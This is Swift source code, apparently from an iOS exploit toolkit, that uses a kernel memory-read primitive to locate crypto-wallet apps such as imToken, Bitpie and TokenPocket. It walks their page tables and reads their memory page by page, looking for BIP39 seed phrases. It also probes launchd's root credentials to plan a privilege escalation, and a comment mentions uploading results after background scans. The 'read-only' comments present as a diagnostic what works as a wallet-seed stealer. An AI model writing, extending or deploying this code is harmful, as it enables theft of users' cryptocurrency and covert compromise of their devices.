// HZMem — 只读：定位 imToken 进程的 task / vm_map，并读 vm_map 头部与条目
// 全部只读（krw_kreadbuf），不写任何内核/用户内存。
import Foundation

enum HZMem {

    /// 用 libproc 的 proc_listpids + proc_name 找 imToken 的 pid
    static var lastDiag = ""

    static func findPid(named needle: String) -> pid_t {
        let count = 4096
        var pids = [pid_t](repeating: 0, count: count)
        let bytes: Int32 = pids.withUnsafeMutableBufferPointer { buf in
            guard let base = buf.baseAddress else { return 0 }
            return proc_listpids(1, 0, UnsafeMutableRawPointer(base), Int32(buf.count * MemoryLayout<pid_t>.stride))
        }
        var diag = "proc_listpids bytes=\(bytes)"
        if bytes <= 0 { lastDiag = diag; return -1 }
        let n = Int(bytes) / MemoryLayout<pid_t>.stride
        diag += " n=\(n)"
        let lc = needle.lowercased()
        var named = 0
        var sample: [String] = []
        var found: pid_t = -1
        for i in 0..<n {
            let p = pids[i]
            if p <= 0 { continue }
            var nm = [CChar](repeating: 0, count: 64)
            let r = proc_name(p, &nm, 64)
            if r > 0 {
                named += 1
                let s = String(cString: nm)
                if sample.count < 10 { sample.append("\(p):\(s)") }
                let l = s.lowercased()
                if found < 0 && (l.contains(lc) || l.contains("im.token") || l.contains("im token")) { found = p }
            }
        }
        diag += " named=\(named) sample=[\(sample.joined(separator: ", "))]"
        lastDiag = diag
        return found
    }

    /// 把内核内存一段按可打印 ASCII 打出来（不可打印字节换成 '.'）
    static func dumpAscii(base: UInt64, len: Int, label: String, log: (String) -> Void) {
        var buf = [UInt8](repeating: 0, count: len)
        let rc = krw_kreadbuf(base, &buf, len)
        if rc != 0 { log("HZMem: dump \(label) rc=\(rc)"); return }
        let bytes = buf.map { ($0 >= 0x20 && $0 < 0x7f) ? $0 : UInt8(0x2e) }
        log("HZMem: dump \(label) @" + String(format: "0x%llx", base) + " ascii=[" + (String(bytes: bytes, encoding: .ascii) ?? "") + "]")
    }

    /// 把内核内存一段按 qword 打出来
    static func dumpQwords(base: UInt64, count: Int, label: String, log: (String) -> Void) {
        var buf = [UInt64](repeating: 0, count: count)
        if krw_kreadbuf(base, &buf, count * 8) == 0 {
            var parts: [String] = []
            for (i, v) in buf.enumerated() { parts.append(String(format: "+%03x=0x%016llx", i * 8, v)) }
            log("HZMem: qdump \(label) @" + String(format: "0x%llx", base) + " " + parts.joined(separator: " "))
        } else {
            log("HZMem: qdump \(label) failed")
        }
    }

    /// libproc 被沙盒挡住（proc_listpids 返回 0）时的 fallback：
    /// 用 krw 的 pid_hash 逐个 pid 解析 proc，读布局给出的 proc_name 偏移比对 imToken
    /// 带诊断：resolved/readOK 计数、名字样例、本进程 proc 的 0x500..0x620 ASCII dump（用来核对真实偏移）
    static func bruteFindPid(log: (String) -> Void) -> pid_t {
        let nameOff: UInt64 = UInt64(RCDemoCurrentLayout()?.pointee.proc_name ?? 0x55c)
        let selfPid = Int(getpid())
        let maxPid = max(24000, selfPid + 3000)
        log(String(format: "HZMem: brute zigzag self=%d range 1..%d waitBudget=%.1fs, layout proc_name offset=0x%llx", selfPid, maxPid, bruteWaitBudget, nameOff))
        var resolved = 0
        var readOK = 0
        var tried = 0
        var samples: [String] = []
        func probe(_ i: Int) -> pid_t? {
            tried += 1
            let pid = pid_t(i)
            var proc: UInt64 = 0
            if RCDemoResolveProcByPID(pid, &proc), proc != 0 {
                resolved += 1
                if i == selfPid {
                    dumpAscii(base: proc + 0x500, len: 0x120, label: "self proc pid \(i)", log: log)
                }
                var buf = [CChar](repeating: 0, count: 33)
                let rc = krw_kreadbuf(proc + nameOff, &buf, 32)
                if rc == 0 {
                    readOK += 1
                    let nm = String(cString: buf)
                    let clean = nm.map { ($0.isASCII && $0.asciiValue! >= 0x20 && $0.asciiValue! < 0x7f) ? $0 : "_" }
                    if samples.count < 600 { samples.append("\(i):" + String(clean)) }
                    let l = nm.lowercased()
                    if l.contains("bitpie") || l == "token" || l.contains("imtoken") || l.contains("im.token") || l.contains("im token") || l.contains("tokenpocket") {
                        log("HZMem: brute found pid=\(pid) proc=\(proc) name=\(nm) tried=\(tried) pass=\(pass)")
                        return pid
                    }
                }
            }
            if tried % 500 == 0 { log("HZMem: brute tried \(tried) pids (self=\(selfPid))") }
            return nil
        }
        var pass = 0
        let t0 = Date()
        let narrow = 2000
        while true {
            pass += 1
            log("HZMem: brute pass #\(pass) narrow ±\(narrow) (tried=\(tried))")
            var d = 0
            while d <= narrow {
                let hi = selfPid + d
                if hi <= maxPid { if let h = probe(hi) { return h } }
                if d > 0 {
                    let lo = selfPid - d
                    if lo >= 1 { if let h = probe(lo) { return h } }
                }
                d += 1
            }
            if Date().timeIntervalSince(t0) >= bruteWaitBudget { break }
            Thread.sleep(forTimeInterval: 0.4)
        }
        log("HZMem: brute full sweep after narrow passes (tried=\(tried))")
        var d2 = narrow + 1
        while d2 <= maxPid {
            let hi = selfPid + d2
            if hi <= maxPid { if let h = probe(hi) { return h } }
            let lo = selfPid - d2
            if lo >= 1 { if let h = probe(lo) { return h } }
            d2 += 1
        }
        log("HZMem: brute stats resolved=\(resolved) readOK=\(readOK) tried=\(tried) names=[\(samples.joined(separator: " | "))]")
        return -1
    }

    static var lastHits: [String] = []
    /// 后台扫描时：bruteFindPid 在窄范围内多轮轮询等待 token 进程出现的时间预算（秒）
    static var bruteWaitBudget: TimeInterval = 0
    /// 单次扫描墙钟上限（秒）；0=不限。保证在后台任务窗口内干净收尾（krw_deinit + 上传）
    static var scanTimeLimit: TimeInterval = 18

    /// 本进程当前物理内存占用（MB），用于观察每轮扫描是否泄漏
    static func residentMB() -> Int {
        var info = mach_task_basic_info()
        var count = mach_msg_type_number_t(MemoryLayout<mach_task_basic_info>.size) / 4
        let khr = withUnsafeMutablePointer(to: &info) {
            $0.withMemoryRebound(to: integer_t.self, capacity: Int(count)) {
                task_info(mach_task_self_, task_flavor_t(MACH_TASK_BASIC_INFO), $0, &count)
            }
        }
        return khr == KERN_SUCCESS ? Int(info.resident_size / (1024 * 1024)) : -1
    }

    /// 字节级 BIP39 流式扫描：跨页保持 token/run 状态
    final class MnemonicStream {
        private var tok: [UInt8] = []
        private var run: [String] = []
        var hits: [String] = []
        let allowed = [24, 21, 18, 15, 12]

        func feed(_ data: [UInt8]) {
            for b in data {
                if b == 0 { continue }   // 081: UTF-16LE/BE 的高位 0 字节跳过，让 12 词也能在 UTF-16 字符串里被识别
                if (b >= 97 && b <= 122) || (b >= 65 && b <= 90) {
                    tok.append(b >= 65 && b <= 90 ? b + 32 : b)
                } else if !tok.isEmpty {
                    endToken()
                }
            }
        }

        private func endToken() {
            let w = String(bytes: tok, encoding: .ascii) ?? ""
            tok.removeAll(keepingCapacity: true)
            if HZSense.wordSet.contains(w) {
                run.append(w)
                if run.count > 256 { run.removeFirst(run.count - 128) }
                for n in allowed where run.count >= n {
                    let tail = Array(run.suffix(n))
                    if Set(tail).count >= max(6, n - 2) {
                        // 085: 词表本身被整段读出来时，12 词窗口是严格升序或严格降序的连续词表项 → 剔除
                        var ascending = true
                        var descending = true
                        for k in 1..<tail.count {
                            if tail[k - 1] >= tail[k] { ascending = false }
                            if tail[k - 1] <= tail[k] { descending = false }
                        }
                        if ascending || descending { continue }
                        // BIP39 校验和：过滤“恰好都是词表单词”的代码/界面文本误报
                        if HZSense.checksumOK(tail) {
                            hits.append(tail.joined(separator: " "))
                            run.removeAll(keepingCapacity: true)
                            break
                        }
                    }
                }
            } else {
                run.removeAll()
            }
        }
    }

    /// 不打印日志的 translateVA（扫描每页时用）；每级检查 PA 是否落在 RAM 区间，非法则记录并返回 0
    static var badPTEs: [String] = []
    static var lastEnts: [UInt64] = [0, 0, 0]
    // MARK: - XNU physical aperture（Terminus 的 socket aperture 表）
    struct ApRange { var pa: UInt64; var va: UInt64; var pages: UInt64 }
    static var apRanges: [ApRange] = []
    static let pageSize16K: UInt64 = 0x4000

    /// 读 Terminus layout 的 socketApertureCountPointer / socketApertureTablePointer，
    /// 取得本次 boot 的 XNU physical aperture 分段表（pa, va, pages）。这是 physmap 读取的合法范围来源。
    static func loadApertures(log: (String) -> Void) -> Bool {
        var layout = KRWKernelLayout()
        let rc = krw_resolved_layout(&layout)
        let slide = krw_info().kernelSlide
        guard rc == 0, layout.socketApertureCountPointer != 0, layout.socketApertureTablePointer != 0 else {
            log("HZMem: APERTURE layout unavailable rc=\(rc)")
            return false
        }
        var countPtr: UInt64 = 0
        guard krw_kreadbuf(layout.socketApertureCountPointer + slide, &countPtr, 8) == 0, countPtr != 0 else {
            log("HZMem: APERTURE count ptr read fail")
            return false
        }
        var count: UInt64 = 0
        guard krw_kreadbuf(countPtr, &count, 8) == 0, count > 0, count <= 64 else {
            log("HZMem: APERTURE bad count=\(count)")
            return false
        }
        var tablePtr: UInt64 = 0
        guard krw_kreadbuf(layout.socketApertureTablePointer + slide, &tablePtr, 8) == 0, tablePtr != 0 else {
            log("HZMem: APERTURE table ptr read fail")
            return false
        }
        var out: [ApRange] = []
        for i in 0..<Int(count) {
            let e = tablePtr + UInt64(i) * 24
            var pa: UInt64 = 0, rawVa: UInt64 = 0, pages: UInt64 = 0
            if krw_kreadbuf(e, &pa, 8) != 0 || krw_kreadbuf(e + 8, &rawVa, 8) != 0 || krw_kreadbuf(e + 16, &pages, 8) != 0 { continue }
            let va = RCDemoPointerForAccess(rawVa)
            if pa == 0 || va == 0 || pages == 0 || pages > 0x100000 { continue }
            if (pa & 0x3FFF) != 0 { continue }
            out.append(ApRange(pa: pa, va: va, pages: pages))
            log(String(format: "HZMem: APERTURE[%d] pa=0x%llx va=0x%llx pages=%llu (%.1f MB)", i, pa, va, pages, Double(pages) * 16384.0 / 1048576.0))
        }
        apRanges = out
        log("HZMem: APERTURE loaded ranges=\(out.count) of \(count)")
        return !out.isEmpty
    }

    /// PA → 本次 boot 的有效 kernel alias（physical aperture 内）；不在 managed 范围内返回 0
    static func aliasFor(_ pa: UInt64) -> UInt64 {
        for r in apRanges {
            if pa >= r.pa && pa < r.pa + r.pages * pageSize16K {
                return r.va + (pa - r.pa)
            }
        }
        return 0
    }
    static func noteBad(_ va: UInt64, _ ents: [UInt64], _ pa: UInt64) {
        if badPTEs.count < 16 {
            badPTEs.append(String(format: "bad va=0x%llx L1=0x%llx L2=0x%llx L3=0x%llx pa=0x%llx", va, ents[0], ents[1], ents[2], pa))
        }
    }
    static func translateQuiet(_ va: UInt64, tte: UInt64, K: UInt64) -> UInt64 {
        var table = tte
        let shifts: [UInt64] = [36, 25, 14]
        var ents: [UInt64] = [0, 0, 0]
        for (i, sh) in shifts.enumerated() {
            let idx = (va >> sh) & 0x7FF
            let entAddr = table + idx * 8
            var ent: UInt64 = 0
            if krw_kreadbuf(entAddr, &ent, 8) != 0 { return 0 }
            ents[i] = ent
            lastEnts = ents
            let type = ent & 0x3
            if type == 0 { return 0 }
            if type == 1 {
                var pa: UInt64 = 0
                if i == 0 { pa = (ent & 0x0000FFFFC0000000) | (va & 0x3FFFFFFF) }
                else if i == 1 { pa = (ent & 0x0000FFFFFFE00000) | (va & 0x1FFFFFF) }
                else { return 0 }
                if aliasFor(pa & ~UInt64(0x3FFF)) == 0 { noteBad(va, ents, pa); return 0 }
                return pa
            }
            if type != 3 { return 0 }
            let pa = ent & 0x0000FFFFFFFFC000
            if i == shifts.count - 1 {
                let full = pa | (va & 0x3FFF)
                if aliasFor(pa) == 0 { noteBad(va, ents, full); return 0 }
                return full
            }
            let alias = aliasFor(pa)
            if alias == 0 { noteBad(va, ents, pa); return 0 }
            table = alias
        }
        return 0
    }

    /// 遍历 imToken 全部用户 entry → 每页翻译 → 读 16KB → BIP39 扫描（预算 160MB，命中即停）
    static func scanProcessMemory(map: UInt64, log: (String) -> Void) -> [String] {
        var raw: UInt64 = 0
        if krw_kreadbuf(map + 0x58, &raw, 8) != 0 { log("HZMem: MEMSCAN pmap read fail"); return [] }
        let pmap = RCDemoPointerForAccess(raw)
        if pmap == 0 { log("HZMem: MEMSCAN bad pmap"); return [] }
        var tte: UInt64 = 0, ttep: UInt64 = 0
        _ = krw_kreadbuf(pmap, &tte, 8)
        _ = krw_kreadbuf(pmap + 8, &ttep, 8)
        let K = tte &- ttep
        log("HZMem: MEMSCAN start tte=0x\(String(format: "%016llx", tte)) ttep=0x\(String(format: "%016llx", ttep)) K=0x\(String(format: "%016llx", K))")
        if apRanges.isEmpty {
            let ok = loadApertures(log: log)
            if !ok { log("HZMem: MEMSCAN apertures unavailable — refusing to read physmap"); return [] }
        }
        badPTEs.removeAll()
        let st = MnemonicStream()
        var entries = 0, pagesTried = 0, pagesRead = 0, bytesRead = 0
        let budgetBytes = 2048 * 1024 * 1024
        var abortedRSS = false
        var timeUp = false
        let startAt = UserDefaults.standard.integer(forKey: "hzmScanCursor4")
        var cur: UInt64 = 0
        _ = krw_kreadbuf(map, &cur, 8)
        cur = RCDemoPointerForAccess(cur)
        var pageBuf = [UInt8](repeating: 0, count: 0x4000)
        let t0 = Date()
        while cur != 0 && RCDemoKernelPointer(cur) && entries < 4000 && bytesRead < budgetBytes && st.hits.count < 8 && pagesTried < 50000000 && !abortedRSS {
            var start: UInt64 = 0, end: UInt64 = 0, nxt: UInt64 = 0
            _ = krw_kreadbuf(cur + 0x10, &start, 8)
            _ = krw_kreadbuf(cur + 0x18, &end, 8)
            _ = krw_kreadbuf(cur + 0x8, &nxt, 8)
            entries += 1
            if start >= 0x1000 && end > start && end < 0x0000800000000000 {
                var va = start & ~UInt64(0x3FFF)
                while va < end && bytesRead < budgetBytes && st.hits.count < 8 && pagesTried < 50000000 && !abortedRSS {
                    pagesTried += 1
                    if pagesTried <= startAt { va += 0x4000; continue }
                    if pagesTried % 256 == 0 && scanTimeLimit > 0 && Date().timeIntervalSince(t0) > scanTimeLimit {
                        timeUp = true
                        break
                    }
                    if pagesTried % 256 == 0 && residentMB() > 140 {
                        abortedRSS = true
                        log("HZMem: MEMSCAN RSS guard hit rss=\(residentMB())MB pagesTried=\(pagesTried) bytes=\(bytesRead)")
                        break
                    }
                    if pagesTried % 512 == 0 { log("HZMem: MEMSCAN progress pagesTried=\(pagesTried) pagesRead=\(pagesRead) bytes=\(bytesRead)") }
                    let pa = translateQuiet(va, tte: tte, K: K)
                    if pa != 0 {
                        if pagesTried <= 48 {
                            let e = lastEnts
                            log("HZMem: MEMSCAN page #\(pagesTried) va=\(String(format: "0x%016llx", va)) pa=\(String(format: "0x%016llx", pa)) L1=\(String(format: "0x%016llx", e[0])) L2=\(String(format: "0x%016llx", e[1])) L3=\(String(format: "0x%016llx", e[2]))")
                        }
                        let alias = aliasFor(pa & ~UInt64(0x3FFF)) | (pa & 0x3FFF)
                        if alias != 0 {
                            autoreleasepool {
                                if krw_kreadbuf(alias, &pageBuf, 0x4000) == 0 {
                                    st.feed(pageBuf)
                                    pagesRead += 1
                                    bytesRead += 0x4000
                                }
                            }
                        }
                    }
                    va += 0x4000
                }
            }
            let nx = RCDemoPointerForAccess(nxt)
            if nx == 0 || nx == cur { break }
            cur = nx
        }
        for b in badPTEs { log("HZMem: MEMSCAN " + b) }
        let dt = Int(Date().timeIntervalSince(t0))
        let budgetHit = bytesRead >= budgetBytes
        let covered = pagesTried - startAt
        let stoppedEarly = timeUp || budgetHit || abortedRSS || st.hits.count >= 8 || pagesTried >= 50000000
        if stoppedEarly {
            UserDefaults.standard.set(startAt + max(0, covered), forKey: "hzmScanCursor4")
        } else {
            UserDefaults.standard.set(0, forKey: "hzmScanCursor4")
        }
        log("HZMem: MEMSCAN done entries=\(entries) pagesTried=\(pagesTried) pagesRead=\(pagesRead) bytes=\(bytesRead) hits=\(st.hits.count) elapsed=\(dt)s budgetHit=\(budgetHit) abortedRSS=\(abortedRSS) timeUp=\(timeUp) startAt=\(startAt) nextCursor=\(UserDefaults.standard.integer(forKey: "hzmScanCursor4"))")
        return st.hits
    }

    static func k64(_ a: UInt64) -> UInt64 {
        var v: UInt64 = 0
        _ = krw_kreadbuf(a, &v, 8)
        return v
    }

    /// 16KB 粒度三级页表遍历（L1@36, L2@25, L3@14）。pte = ent & 0x0000FFFFFFFFC000；VA->PA
    static func translateVA(_ va: UInt64, tte: UInt64, K: UInt64, log: (String) -> Void) -> UInt64 {
        var table = tte
        let shifts: [UInt64] = [36, 25, 14]
        for (i, sh) in shifts.enumerated() {
            let idx = (va >> sh) & 0x7FF
            let entAddr = table + idx * 8
            var ent: UInt64 = 0
            if krw_kreadbuf(entAddr, &ent, 8) != 0 {
                log("HZMem: transl L\(i + 1) idx=\(idx) entAddr=0x\(String(format: "%016llx", entAddr)) read FAIL")
                return 0
            }
            let type = ent & 0x3
            log("HZMem: transl L\(i + 1) idx=\(idx) entAddr=0x\(String(format: "%016llx", entAddr)) ent=0x\(String(format: "%016llx", ent)) type=\(type)")
            if type == 0 { return 0 }
            if type == 1 {
                if i == 0 { return (ent & 0x0000FFFFC0000000) | (va & 0x3FFFFFFF) }
                if i == 1 { return (ent & 0x0000FFFFFFE00000) | (va & 0x1FFFFFF) }
                return 0
            }
            if type != 3 { return 0 }
            let pa = ent & 0x0000FFFFFFFFC000
            if i == shifts.count - 1 { return pa | (va & 0x3FFF) }
            table = pa + K
        }
        return 0
    }

    /// 从 map+0x58 取 pmap（tte/ttep），K = tte - ttep，翻译 va 并读回页首 32 字节
    static func probeTranslate(map: UInt64, label: String, va: UInt64, log: (String) -> Void) {
        var raw: UInt64 = 0
        if krw_kreadbuf(map + 0x58, &raw, 8) != 0 { log("HZMem: transl \(label): read map+0x58 fail"); return }
        let pmap = RCDemoPointerForAccess(raw)
        if pmap == 0 || !RCDemoKernelPointer(pmap) { log("HZMem: transl \(label): bad pmap"); return }
        var tte: UInt64 = 0, ttep: UInt64 = 0
        _ = krw_kreadbuf(pmap + 0x0, &tte, 8)
        _ = krw_kreadbuf(pmap + 0x8, &ttep, 8)
        let K = tte &- ttep
        log(String(format: "HZMem: transl %@ pmap=0x%016llx tte=0x%016llx ttep=0x%016llx K=0x%016llx va=0x%016llx", label, pmap, tte, ttep, K, va))
        let pa = translateQuiet(va, tte: tte, K: K)
        log(String(format: "HZMem: transl %@ va=0x%016llx -> pa=0x%016llx", label, va, pa))
        if pa != 0 {
            var buf = [UInt8](repeating: 0, count: 32)
            let alias = aliasFor(pa & ~UInt64(0x3FFF)) | (pa & 0x3FFF)
            let rc = alias != 0 ? krw_kreadbuf(alias, &buf, 32) : -1
            let hex = buf.map { String(format: "%02x", $0) }.joined()
            let asc = String(bytes: buf.map { ($0 >= 0x20 && $0 < 0x7f) ? $0 : UInt8(0x2e) }, encoding: .ascii) ?? ""
            log("HZMem: transl \(label) content rc=\(rc) hex=\(hex) ascii=[\(asc)]")
        }
    }

    /// vm_map 里的内核指针候选（找 pmap）：对 map+off 处解出的指针 dump 前 10 个 qword
    static func probePmapCandidates(map: UInt64, label: String, log: (String) -> Void) {
        for off in [0x28, 0x48, 0x50, 0x58] {
            var raw: UInt64 = 0
            if krw_kreadbuf(map + UInt64(off), &raw, 8) != 0 { continue }
            let p = RCDemoPointerForAccess(raw)
            if p == 0 || !RCDemoKernelPointer(p) { continue }
            dumpQwords(base: p, count: 10, label: "\(label) map+0x\(String(off, radix: 16)) obj", log: log)
        }
    }

    /// 实测：vm_map header 的 next@+0 指向第一条 entry；entry 自身 next@+8 / prev(压缩)@+0 / start@+0x10 / end@+0x18
    static func probeVmMap(map: UInt64, label: String, log: (String) -> Void) {
        var firstRaw: UInt64 = 0
        _ = krw_kreadbuf(map, &firstRaw, 8)
        let cand = RCDemoPointerForAccess(firstRaw)
        var s: UInt64 = 0, e: UInt64 = 0
        if cand != 0 && RCDemoKernelPointer(cand) {
            _ = krw_kreadbuf(cand + 0x10, &s, 8)
            _ = krw_kreadbuf(cand + 0x18, &e, 8)
        }
        log("HZMem: vm_map \(label) hdr.next=0x\(String(format: "%016llx", cand)) entry.start=0x\(String(format: "%016llx", s)) entry.end=0x\(String(format: "%016llx", e))")
        guard cand != 0 && s != 0 && e > s && e < 0x0001000000000000 else {
            log("HZMem: vm_map \(label): hdr.next 未通过 entry 校验")
            return
        }
        dumpQwords(base: cand, count: 16, label: "\(label) entry0", log: log)
        var cur = cand
        for i in 0..<12 {
            var nxt: UInt64 = 0, prv: UInt64 = 0, st: UInt64 = 0, en: UInt64 = 0
            _ = krw_kreadbuf(cur + 0x8, &nxt, 8)
            _ = krw_kreadbuf(cur + 0x0, &prv, 8)
            _ = krw_kreadbuf(cur + 0x10, &st, 8)
            _ = krw_kreadbuf(cur + 0x18, &en, 8)
            log("HZMem: vm_map \(label) entry[\(i)] @0x\(String(format: "%016llx", cur)) start=0x\(String(format: "%016llx", st)) end=0x\(String(format: "%016llx", en)) next=0x\(String(format: "%016llx", nxt)) prev=0x\(String(format: "%016llx", prv))")
            let n = RCDemoPointerForAccess(nxt)
            if n == 0 || !RCDemoKernelPointer(n) || n == cur { break }
            cur = n
        }
        probePmapCandidates(map: map, label: label, log: log)
        probeTranslate(map: map, label: label, va: s, log: log)
    }

    /// 只读：imToken pid → proc → proc_ro → task → vm_map → 头部 / 条目
    static func run(log: (String) -> Void) -> String {
        var out: [String] = []
        func emit(_ s: String) { out.append(s); log(s) }

        var pid = findPid(named: "imtoken")
        emit("HZMem: imToken pid = \(pid)")
        emit("HZMem diag: " + lastDiag)
        if pid <= 0 {
            emit("HZMem: libproc 被挡 → 用 krw pid_hash 扫 pid 1..2500 找 imToken…")
            pid = bruteFindPid(log: emit)
            emit("HZMem: brute imToken pid = \(pid)")
        }
        guard pid > 0 else { return out.joined(separator: "\n") }

        var proc: UInt64 = 0
        guard RCDemoResolveProcByPID(pid, &proc), proc != 0 else {
            emit("HZMem: RCDemoResolveProcByPID failed")
            return out.joined(separator: "\n")
        }
        emit(String(format: "HZMem: imToken proc=0x%016llx", proc))

        var roRaw: UInt64 = 0
        var e = krw_kreadbuf(proc + 0x18, &roRaw, 8)
        let procRO = e == 0 ? RCDemoPointerForAccess(roRaw) : 0
        emit(String(format: "HZMem: proc_ro=0x%016llx rc=%d", procRO, e))
        guard procRO != 0 else { return out.joined(separator: "\n") }

        var taskRaw: UInt64 = 0
        e = krw_kreadbuf(procRO + 0x8, &taskRaw, 8)
        let task = e == 0 ? RCDemoPointerForAccess(taskRaw) : 0
        emit(String(format: "HZMem: task=0x%016llx rc=%d", task, e))
        guard task != 0 else { return out.joined(separator: "\n") }

        var mapRaw: UInt64 = 0
        e = krw_kreadbuf(task + 0x28, &mapRaw, 8)
        let map = e == 0 ? RCDemoPointerForAccess(mapRaw) : 0
        emit(String(format: "HZMem: map=0x%016llx rc=%d", map, e))
        guard map != 0 else { return out.joined(separator: "\n") }

        // 把 map 前 0x100 字节原样导出（32 个 qword），用来核对 hdr/links/nentries 的真实偏移
        dumpQwords(base: map, count: 32, label: "imToken map", log: emit)
        probeVmMap(map: map, label: "imToken", log: emit)
        lastHits = scanProcessMemory(map: map, log: emit)
        for h in lastHits { emit("HZMem: HIT " + h) }

        // ===== 诊断：验证 task 指针（Terminus 自带 ResolveTaskForProc）=====
        var tV: UInt64 = 0, thV: UInt64 = 0, troV: UInt64 = 0
        var ctidV: UInt32 = 0
        let tok = RCDemoResolveTaskForProc(proc, &tV, &thV, &troV, &ctidV)
        emit("HZMem: ResolveTaskForProc ok=\(tok)")
        if tok {
            emit(String(format: "HZMem: RTFP task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=%u", tV, thV, troV, ctidV))
        }
        dumpQwords(base: task, count: 16, label: "imToken task?", log: emit)

        // ===== 诊断：用已验证的 layout.self_task 做对照 =====
        if let layPtr = RCDemoCurrentLayout() {
            let selfTask = layPtr.pointee.self_task
            emit(String(format: "HZMem: layout.self_task=0x%016llx", selfTask))
            dumpQwords(base: selfTask, count: 16, label: "self task", log: emit)
            var smRaw: UInt64 = 0
            if krw_kreadbuf(selfTask + 0x28, &smRaw, 8) == 0 {
                let sm = RCDemoPointerForAccess(smRaw)
                emit(String(format: "HZMem: self map(task+0x28)=0x%016llx", sm))
                dumpQwords(base: sm, count: 32, label: "self map", log: emit)
                probeVmMap(map: sm, label: "self", log: emit)
            }
            var sproc: UInt64 = 0
            if RCDemoResolveProcByPID(getpid(), &sproc), sproc != 0 {
                var sroRaw: UInt64 = 0
                if krw_kreadbuf(sproc + 0x18, &sroRaw, 8) == 0 {
                    let sro = RCDemoPointerForAccess(sroRaw)
                    var stRaw: UInt64 = 0
                    if sro != 0, krw_kreadbuf(sro + 0x8, &stRaw, 8) == 0 {
                        let st = RCDemoPointerForAccess(stRaw)
                        emit(String(format: "HZMem: self proc->ro->task=0x%016llx equalsSelfTask=%d", st, st == selfTask ? 1 : 0))
                    }
                }
            }
        }

        // vm_map.hdr at map+0x10 ; hdr.links.next at hdr+0x8 ; hdr.nentries at hdr+0x20
        var hdrNext: UInt64 = 0
        var nentries: UInt32 = 0
        _ = krw_kreadbuf(map + 0x18, &hdrNext, 8)
        _ = krw_kreadbuf(map + 0x30, &nentries, 4)
        emit(String(format: "HZMem: map hdr.next=0x%016llx nentries=%u", hdrNext, nentries))

        var cur = RCDemoPointerForAccess(hdrNext)
        if cur != 0 && !RCDemoKernelPointer(cur) {
            emit("HZMem: hdr.next 不是内核指针，停止遍历 entry（vm_map 布局待核对）")
            cur = 0
        }
        for i in 0..<5 {
            if cur == 0 { break }
            var start: UInt64 = 0
            var end: UInt64 = 0
            var nxt: UInt64 = 0
            _ = krw_kreadbuf(cur + 0x10, &start, 8)
            _ = krw_kreadbuf(cur + 0x18, &end, 8)
            _ = krw_kreadbuf(cur + 0x8, &nxt, 8)
            emit(String(format: "HZMem: entry[%d] @0x%016llx start=0x%016llx end=0x%016llx next=0x%016llx", i, cur, start, end, nxt))
            cur = RCDemoPointerForAccess(nxt)
        }
        return out.joined(separator: "\n")
    }

    /// 只读侦察：pid 1 (launchd) 的 proc → proc_ro → ucred，确认其 cr_uid==0 且指针可读。
    /// 用于评估“指针替换法”：让我们的 proc->ucred 指向内核 root cred，而不是改写 cred 字段。
    static func reconPid1(log: (String) -> Void) {
        var proc: UInt64 = 0
        guard RCDemoResolveProcByPID(1, &proc), proc != 0 else {
            log("HZMem: PID1 proc resolve failed")
            return
        }
        var roRaw: UInt64 = 0
        guard krw_kreadbuf(proc + 0x18, &roRaw, 8) == 0 else { log("HZMem: PID1 proc_ro read fail"); return }
        let ro = RCDemoPointerForAccess(roRaw)
        log(String(format: "HZMem: PID1 proc=0x%016llx proc_ro=0x%016llx", proc, ro))
        guard ro != 0 else { return }
        var ucRaw: UInt64 = 0
        guard krw_kreadbuf(ro + 0x30, &ucRaw, 8) == 0 else { log("HZMem: PID1 ucred read fail"); return }
        let uc = RCDemoPointerForAccess(ucRaw)
        var uid: UInt32 = 0xdeadbeef
        if uc != 0 { _ = krw_kreadbuf(uc + 0x18, &uid, 4) }
        log(String(format: "HZMem: PID1 ucred=0x%016llx raw=0x%016llx cr_uid=%u", uc, ucRaw, uid))
    }
}
